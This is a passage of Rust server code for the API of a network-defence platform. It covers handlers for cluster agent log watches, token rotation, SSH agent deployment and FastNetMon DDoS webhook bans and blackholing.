            .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({ "error": format!("agent proxy: {e}") }))))?;
        let status = StatusCode::from_u16(resp.status().as_u16()).unwrap_or(StatusCode::BAD_GATEWAY);
        let body: Value = resp.json().await.unwrap_or_else(|_| json!({"error": "invalid agent json"}));
        if !status.is_success() {
            return Err((status, Json(body)));
        }
        return Ok(Json(body));
    }
    let files = sigdb::learning::discover_log_files(
        std::path::Path::new(req.path.trim()),
        req.max_depth,
        req.max_files,
    );
    Ok(Json(json!({
        "path": req.path.trim(),
        "count": files.len(),
        "files": files,
    })))
}

async fn handle_cluster_learning_discover_logs(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<DiscoverLogsReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    if !state.cluster.verify_agent_token(&headers) {
        return Err((StatusCode::UNAUTHORIZED, Json(json!({"error": "invalid agent token"}))));
    }
    let files = sigdb::learning::discover_log_files(
        std::path::Path::new(req.path.trim()),
        req.max_depth,
        req.max_files,
    );
    Ok(Json(json!({
        "path": req.path.trim(),
        "count": files.len(),
        "files": files,
    })))
}

async fn handle_get_log_watches(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Query(q): Query<HashMap<String, String>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    if let Some(aid) = q.get("agent_id") {
        if is_all_nodes(aid) {
            let mut results: Vec<(String, Result<Vec<Value>, String>)> = Vec::new();
            let local_ws: Vec<Value> = crate::analyzer::log_watch::load_log_watches(&state.data_dir)
                .into_iter()
                .map(|w| {
                    let mut v = serde_json::to_value(w).unwrap_or_else(|_| json!({}));
                    if let Some(m) = v.as_object_mut() {
                        m.insert("agent_id".into(), json!("server"));
                    }
                    v
                })
                .collect();
            results.push(("server".to_string(), Ok(local_ws)));

            let client = proxy_client();
            let token = state.cluster.agent_token();
            let mut set = tokio::task::JoinSet::new();
            for (agent_id, base) in online_agent_targets(&state) {
                let cli = client.clone();
                let tok = token.clone();
                set.spawn(async move {
                    let res = async {
                        let resp = cli
                            .get(format!("{base}/api/v1/cluster/learning/log-watches"))
                            .bearer_auth(&tok)
                            .send()
                            .await
                            .map_err(|e| format!("proxy: {e}"))?;
                        let st = resp.status();
                        let val: Value = resp.json().await.map_err(|_| "invalid json".to_string())?;
                        if !st.is_success() {
                            let msg = val.get("error").and_then(|v| v.as_str()).unwrap_or("agent error");
                            return Err(format!("HTTP {st}: {msg}"));
                        }
                        let ws = val
                            .get("log_watches")
                            .and_then(|x| x.as_array())
                            .cloned()
                            .unwrap_or_default()
                            .into_iter()
                            .map(|mut w| {
                                if let Some(m) = w.as_object_mut() {
                                    m.insert("agent_id".into(), json!(agent_id));
                                }
                                w
                            })
                            .collect();
                        Ok(ws)
                    }
                    .await;
                    (agent_id, res)
                });
            }
            while let Some(joined) = set.join_next().await {
                if let Ok(item) = joined {
                    results.push(item);
                }
            }
            results.sort_by(|a, b| a.0.cmp(&b.0));

            let mut all_watches: Vec<Value> = Vec::new();
            let mut nodes: Vec<Value> = Vec::new();
            for (agent_id, res) in results {
                match res {
                    Ok(ws) => {
                        nodes.push(json!({"agent_id": agent_id, "ok": true, "count": ws.len()}));
                        all_watches.extend(ws);
                    }
                    Err(e) => {
                        nodes.push(json!({"agent_id": agent_id, "ok": false, "error": e}));
                    }
                }
            }
            return Ok(Json(json!({
                "mode": "all",
                "log_watches": all_watches,
                "nodes": nodes,
            })));
        }

        if let Some(base) = resolve_agent_url(&state, aid)? {
            let resp = proxy_client()
                .get(format!("{base}/api/v1/cluster/learning/log-watches"))
                .bearer_auth(state.cluster.agent_token())
                .send()
                .await
                .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({ "error": format!("agent proxy: {e}") }))))?;
            let status = StatusCode::from_u16(resp.status().as_u16()).unwrap_or(StatusCode::BAD_GATEWAY);
            let body: Value = resp.json().await.unwrap_or_else(|_| json!({"error": "invalid agent json"}));
            if !status.is_success() {
                return Err((status, Json(body)));
            }
            return Ok(Json(body));
        }
    }
    let watches = crate::analyzer::log_watch::load_log_watches(&state.data_dir);
    Ok(Json(json!({ "log_watches": watches })))
}

async fn handle_cluster_get_log_watches(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    if !state.cluster.verify_agent_token(&headers) {
        return Err((StatusCode::UNAUTHORIZED, Json(json!({"error": "invalid agent token"}))));
    }
    let watches = crate::analyzer::log_watch::load_log_watches(&state.data_dir);
    Ok(Json(json!({ "log_watches": watches })))
}

async fn handle_put_log_watches(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Query(q): Query<HashMap<String, String>>,
    Json(watches): Json<Vec<crate::analyzer::log_watch::LogWatchConfig>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    if let Some(aid) = q.get("agent_id") {
        if let Some(base) = resolve_agent_url(&state, aid)? {
            let resp = proxy_client()
                .put(format!("{base}/api/v1/cluster/learning/log-watches"))
                .bearer_auth(state.cluster.agent_token())
                .json(&watches)
                .send()
                .await
                .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({ "error": format!("agent proxy: {e}") }))))?;
            let status = StatusCode::from_u16(resp.status().as_u16()).unwrap_or(StatusCode::BAD_GATEWAY);
            let body: Value = resp.json().await.unwrap_or_else(|_| json!({"error": "invalid agent json"}));
            if !status.is_success() {
                return Err((status, Json(body)));
            }
            return Ok(Json(body));
        }
    }
    crate::analyzer::log_watch::save_log_watches(&state.data_dir, &watches).map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": e })),
        )
    })?;
    Ok(Json(json!({
        "saved": true,
        "restart_recommended": true,
        "log_watches": watches,
    })))
}

async fn handle_cluster_put_log_watches(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(watches): Json<Vec<crate::analyzer::log_watch::LogWatchConfig>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    if !state.cluster.verify_agent_token(&headers) {
        return Err((StatusCode::UNAUTHORIZED, Json(json!({"error": "invalid agent token"}))));
    }
    crate::analyzer::log_watch::save_log_watches(&state.data_dir, &watches).map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": e })),
        )
    })?;
    Ok(Json(json!({
        "saved": true,
        "restart_recommended": true,
        "log_watches": watches,
    })))
}

// ---------------------------------------------------------------------------
// Cluster Connectivity Settings & SSH Agent Deployment (Pure Rust)
// ---------------------------------------------------------------------------

async fn handle_get_cluster_settings(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let s = state.cluster_settings.read().expect("cluster_settings").clone();
    let active_tok = state.cluster.agent_token();
    let bins = deploy::list_available_binaries(&state.data_dir);
    let snippet = deploy::build_manual_install_snippet(
        &s.advertised_server_url,
        s.agent_listen_port,
        s.default_udp_port,
        s.default_firewall,
        s.default_sniff_autoban,
    );
    Ok(Json(json!({
        "advertised_server_url": s.advertised_server_url,
        "agent_listen_port": s.agent_listen_port,
        "heartbeat_timeout_secs": s.heartbeat_timeout_secs,
        "default_udp_port": s.default_udp_port,
        "default_firewall": s.default_firewall,
        "default_sniff_autoban": s.default_sniff_autoban,
        "agent_token_configured": !active_tok.is_empty(),
        "agent_token_masked": deploy::mask_secret(&active_tok),
        "agent_token_source": if s.agent_token_override.is_empty() { "env" } else { "settings" },
        "available_binaries": bins,
        "manual_install_snippet": snippet,
    })))
}

#[derive(Deserialize)]
struct UpdateClusterSettingsReq {
    #[serde(default)]
    advertised_server_url: Option<String>,
    #[serde(default)]
    agent_listen_port: Option<u16>,
    #[serde(default)]
    heartbeat_timeout_secs: Option<u64>,
    #[serde(default)]
    agent_token: Option<String>,
    #[serde(default)]
    default_udp_port: Option<u16>,
    #[serde(default)]
    default_firewall: Option<bool>,
    #[serde(default)]
    default_sniff_autoban: Option<bool>,
}

async fn handle_put_cluster_settings(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<UpdateClusterSettingsReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let next = {
        let mut s = state.cluster_settings.read().expect("cluster_settings").clone();
        if let Some(url) = req.advertised_server_url {
            let trimmed = url.trim().trim_end_matches('/');
            if !trimmed.is_empty() && !deploy::is_valid_server_url(trimmed) {
                return Err((
                    StatusCode::BAD_REQUEST,
                    Json(json!({ "error": "Некорректный URL сервера (нужен http:// или https://)" })),
                ));
            }
            s.advertised_server_url = trimmed.to_string();
        }
        if let Some(p) = req.agent_listen_port {
            s.agent_listen_port = p;
        }
        if let Some(t) = req.heartbeat_timeout_secs {
            s.heartbeat_timeout_secs = t;
        }
        if let Some(tok) = req.agent_token {
            let t = tok.trim();
            if !t.is_empty() {
                s.agent_token_override = t.to_string();
            }
        }
        if let Some(u) = req.default_udp_port {
            s.default_udp_port = u;
        }
        if let Some(f) = req.default_firewall {
            s.default_firewall = f;
        }
        if let Some(sa) = req.default_sniff_autoban {
            s.default_sniff_autoban = sa;
        }
        s.normalized()
    };
    deploy::save_cluster_settings(&state.data_dir, &next)
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({ "error": e }))))?;
    state.cluster.set_online_ttl_secs(next.heartbeat_timeout_secs);
    if !next.agent_token_override.is_empty() {
        state.cluster.set_agent_token(next.agent_token_override.clone());
    }
    *state.cluster_settings.write().expect("cluster_settings") = next.clone();
    state.trigger_broadcast();
    let active_tok = state.cluster.agent_token();
    let snippet = deploy::build_manual_install_snippet(
        &next.advertised_server_url,
        next.agent_listen_port,
        next.default_udp_port,
        next.default_firewall,
        next.default_sniff_autoban,
    );
    Ok(Json(json!({
        "saved": true,
        "advertised_server_url": next.advertised_server_url,
        "agent_listen_port": next.agent_listen_port,
        "heartbeat_timeout_secs": next.heartbeat_timeout_secs,
        "default_udp_port": next.default_udp_port,
        "default_firewall": next.default_firewall,
        "default_sniff_autoban": next.default_sniff_autoban,
        "agent_token_configured": !active_tok.is_empty(),
        "agent_token_masked": deploy::mask_secret(&active_tok),
        "manual_install_snippet": snippet,
    })))
}

#[derive(Deserialize, Default)]
struct RotateTokenReq {
    #[serde(default)]
    apply_immediately: bool,
}

async fn handle_generate_cluster_token(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: Option<Json<RotateTokenReq>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let apply = body.map(|b| b.0.apply_immediately).unwrap_or(false);
    let token = deploy::generate_random_token();
    if apply {
        let mut s = state.cluster_settings.read().expect("cluster_settings").clone();
        s.agent_token_override = token.clone();
        deploy::save_cluster_settings(&state.data_dir, &s)
            .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({ "error": e }))))?;
        state.cluster.set_agent_token(token.clone());
        *state.cluster_settings.write().expect("cluster_settings") = s;
    }
    Ok(Json(json!({
        "token": token,
        "applied": apply,
    })))
}

async fn handle_cluster_deploy_ssh(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<deploy::DeploySshReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let settings = state.cluster_settings.read().expect("cluster_settings").clone();
    let token = state.cluster.agent_token();
    if token.is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({ "error": "Сначала задайте agent_token в настройках связи с агентами" })),
        ));
    }
    match deploy::deploy_agent_via_ssh(&req, &settings, &token, &state.data_dir).await {
        Ok(resp) => Ok(Json(json!(resp))),
        Err((msg, mut extra)) => {
            if let Some(m) = extra.as_object_mut() {
                m.insert("error".into(), json!(msg));
                m.insert("ok".into(), json!(false));
            } else {
                extra = json!({ "ok": false, "error": msg });
            }
            Err((StatusCode::BAD_GATEWAY, Json(extra)))
        }
    }
}

async fn handle_sensor_status(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let sniffer = state
        .sniffer
        .read()
        .ok()
        .and_then(|g| g.as_ref().map(|h| h.stats()));
    let decoys = state
        .decoys
        .read()
        .map(|g| g.stats())
        .unwrap_or_default();
    let netflow = state.netflow.stats();
    Ok(Json(json!({
        "sniffer": sniffer,
        "netflow": netflow,
        "decoys": decoys,
        "fastnetmon": state.fastnetmon.status_json(),
    })))
}

// ---------------------------------------------------------------------------
// FastNetMon Carrier Integration (Community & Advanced, 100-400 Gbps safe)
// ---------------------------------------------------------------------------

async fn handle_get_fnm_settings(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    Ok(Json(state.fastnetmon.settings_json()))
}

#[derive(Deserialize, Default)]
struct UpdateFnmSettingsReq {
    #[serde(default)]
    enabled: Option<bool>,
    #[serde(default)]
    mode: Option<String>,
    #[serde(default)]
    webhook_token: Option<String>,
    #[serde(default)]
    protected_prefixes: Option<Vec<String>>,
    #[serde(default)]
    under_attack_ttl_secs: Option<u64>,
    #[serde(default)]
    ban_ttl_secs: Option<u64>,
    #[serde(default)]
    max_bans_per_min: Option<u32>,
    #[serde(default)]
    adv_api_url: Option<String>,
    #[serde(default)]
    adv_api_user: Option<String>,
    #[serde(default)]
    adv_api_pass: Option<String>,
    #[serde(default)]
    adv_auto_blackhole: Option<bool>,
    #[serde(default)]
    adv_max_active_blackholes: Option<usize>,
}

async fn handle_put_fnm_settings(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<UpdateFnmSettingsReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let mut s = state.fastnetmon.settings();
    if let Some(v) = req.enabled {
        s.enabled = v;
    }
    if let Some(v) = req.mode {
        s.mode = v;
    }
    if let Some(v) = req.webhook_token {
        if !v.trim().is_empty() {
            s.webhook_token_override = v.trim().to_string();
        }
    }
    if let Some(v) = req.protected_prefixes {
        s.protected_prefixes = v;
    }
    if let Some(v) = req.under_attack_ttl_secs {
        s.under_attack_ttl_secs = v;
    }
    if let Some(v) = req.ban_ttl_secs {
        s.ban_ttl_secs = v;
    }
    if let Some(v) = req.max_bans_per_min {
        s.max_bans_per_min = v;
    }
    if let Some(v) = req.adv_api_url {
        s.adv_api_url = v;
    }
    if let Some(v) = req.adv_api_user {
        s.adv_api_user = v;
    }
    if let Some(v) = req.adv_api_pass {
        if !v.trim().is_empty() {
            s.adv_api_pass_override = v.trim().to_string();
        }
    }
    if let Some(v) = req.adv_auto_blackhole {
        s.adv_auto_blackhole = v;
    }
    if let Some(v) = req.adv_max_active_blackholes {
        s.adv_max_active_blackholes = v;
    }
    let norm = s.normalized();
    fastnetmon::save_settings(&state.data_dir, &norm)
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({ "error": e }))))?;
    state.fastnetmon.update_settings(norm);
    Ok(Json(state.fastnetmon.settings_json()))
}

async fn handle_get_fnm_status(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    Ok(Json(state.fastnetmon.status_json()))
}

async fn process_fnm_webhook(
    state: &Arc<AppState>,
    req: &fastnetmon::FastNetMonWebhookReq,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let cfg = state.fastnetmon.settings();
    if !cfg.enabled {
        return Ok(Json(json!({ "ok": true, "ignored": "integration_disabled" })));
    }

    let action = req.action.trim().to_ascii_lowercase();
    let ip = req.ip.trim();
    let scope_ip = if !req.target_ip.trim().is_empty() {
        req.target_ip.trim()
    } else {
        ip
    };
    if !scope_ip.is_empty() && !state.fastnetmon.matches_protected_prefix(scope_ip) {
        state.fastnetmon.bump_skipped_prefix();
        return Ok(Json(json!({ "ok": true, "ignored": "outside_protected_prefixes" })));
    }

    state.fastnetmon.record_signal(req);
    let attack_type = if req.attack_type.trim().is_empty() {
        "ddos"
    } else {
        req.attack_type.trim()
    };

    if action == "unban" {
        if ip.is_empty() {
            return Err((StatusCode::BAD_REQUEST, Json(json!({ "error": "ip required" }))));
        }
        let owned = state
            .engine
            .snapshot()
            .blocked_ips
            .into_iter()
            .any(|b| b.ip == ip && b.reason.starts_with("fastnetmon:"));
        if owned {
            state.engine.unblock_target(ip);
            state
                .cluster
                .record_ban_delta("remove", ip, "fastnetmon:unban", 0, "server");
            state.fastnetmon.bump_unban();
            state.trigger_broadcast();
            return Ok(Json(json!({ "ok": true, "unbanned": true, "ip": ip })));
        }
        return Ok(Json(json!({ "ok": true, "unbanned": false, "reason": "not_owned_by_fastnetmon" })));
    }

    let learning = state.engine.is_learning_mode_active();
    let mut banned = false;
    let mut skipped_reason = "";

    if action == "ban" {
        if ip.is_empty() || parse_target(ip).is_none() {
            return Err((StatusCode::BAD_REQUEST, Json(json!({ "error": "valid ip required" }))));
        }
        if state.engine.is_whitelisted_str(ip) || state.cluster.is_registered_agent_ip(ip) {
            state.fastnetmon.bump_skipped_whitelist();
            skipped_reason = "whitelisted_or_agent";
        } else if learning {
            skipped_reason = "learning_mode";
        } else if cfg.mode != "sync_bans" {
            skipped_reason = "signal_only_mode";
        } else if !state.fastnetmon.check_and_record_ban_quota() {
            skipped_reason = "rate_limited";
        } else {
            let reason = format!("fastnetmon:{attack_type}");
            let dur = normalize_block_duration_seconds(cfg.ban_ttl_secs);
            banned = state.engine.block_target_with_duration(ip, &reason, 1, dur);
            if banned {
                state
                    .cluster
                    .record_ban_delta("add", ip, &reason, dur, "server");
                state.fastnetmon.bump_ban();
            }
        }
    }

    let origin_prefix = if req.origin_agent_id.trim().is_empty() {
        String::new()
    } else {
        format!("[{}] ", req.origin_agent_id.trim())
    };
    state.engine.record_passive_event(Event {
        id: String::new(),
        timestamp: Utc::now(),
        layer: "fastnetmon".into(),
        category: format!("fnm_{attack_type}"),
        severity: if action == "ban" { "high".into() } else { "medium".into() },
        source_ip: ip.to_string(),
        source_port: 0,
        target: scope_ip.to_string(),
        action: if learning {
            "learning_audit".into()
        } else if banned {
            "fnm_synced_ban".into()
        } else {
            "fnm_under_attack_signal".into()
        },
        details: format!(
            "{origin_prefix}FastNetMon {action}: type={attack_type} dir={} pps={} gbps={:.2} {}",
            req.direction,
            req.pps,
            if req.gbps > 0.0 { req.gbps } else { req.mbps / 1000.0 },
            req.details.trim()
        ),
        payload_hex: String::new(),
        user_agent: String::new(),
    });
    state.trigger_broadcast();

    Ok(Json(json!({
        "ok": true,
        "mode": cfg.mode,
        "under_attack": state.fastnetmon.is_external_under_attack(),
        "banned": banned,
        "skipped": if skipped_reason.is_empty() { Value::Null } else { json!(skipped_reason) },
    })))
}

async fn handle_fnm_webhook(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(mut req): Json<fastnetmon::FastNetMonWebhookReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let provided = headers
        .get(AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
        .and_then(|s| s.strip_prefix("Bearer "))
        .map(str::trim)
        .unwrap_or("");
    if !state
        .fastnetmon
        .verify_webhook_token(provided, &state.admin_token)
    {
        return Err((
            StatusCode::UNAUTHORIZED,
            Json(json!({ "error": "invalid FastNetMon webhook token" })),
        ));
    }

    let upstream = state.fastnetmon.agent_upstream();
    if let Some((_, ref agent_id, _)) = upstream {
        if req.origin_agent_id.trim().is_empty() {
            req.origin_agent_id = agent_id.clone();
        }
    }

    let mut resp = process_fnm_webhook(&state, &req).await?;

    // Agent relay: forward non-blockingly to central server so full cluster gets under_attack / wave / bans.
    if let Some((base, _agent_id, agent_token)) = upstream {
        let payload = req.clone();
        tokio::spawn(async move {
            let Ok(client) = reqwest::Client::builder()
                .timeout(Duration::from_secs(2))
                .no_proxy()
                .build()
            else {
                return;
            };
            let _ = client
                .post(format!("{base}/api/v1/cluster/fastnetmon/relay"))
                .bearer_auth(agent_token)
                .json(&payload)
                .send()
                .await;
        });
        if let Some(m) = resp.0.as_object_mut() {
            m.insert("relayed".into(), json!(true));
        }
    }

    Ok(resp)
}

async fn handle_cluster_fnm_relay(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<fastnetmon::FastNetMonWebhookReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    if !state.cluster.verify_agent_token(&headers) {
        return Err((
            StatusCode::UNAUTHORIZED,
            Json(json!({ "error": "invalid agent token" })),
        ));
    }
    let aid = req.origin_agent_id.trim();
    if !aid.is_empty() && state.cluster.is_agent_revoked(aid) {
        return Err((
            StatusCode::FORBIDDEN,
            Json(json!({ "error": "agent token revoked" })),
        ));
    }
    process_fnm_webhook(&state, &req).await
}

#[derive(Deserialize)]
struct FnmBlackholeReq {
    ip: String,
}

async fn handle_fnm_blackhole(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<FnmBlackholeReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let is_agent = state.cluster.is_registered_agent_ip(req.ip.trim());
    state
        .fastnetmon
        .adv_blackhole(&req.ip, &state.engine, is_agent)
        .await
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(json!({ "error": e }))))?;
    Ok(Json(json!({ "ok": true, "blackholed": req.ip.trim() })))
}

async fn handle_fnm_unblackhole(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Path(ip): Path<String>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    state
        .fastnetmon
        .adv_unblackhole(&ip)
        .await
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(json!({ "error": e }))))?;
    Ok(Json(json!({ "ok": true, "removed": ip.trim() })))
}
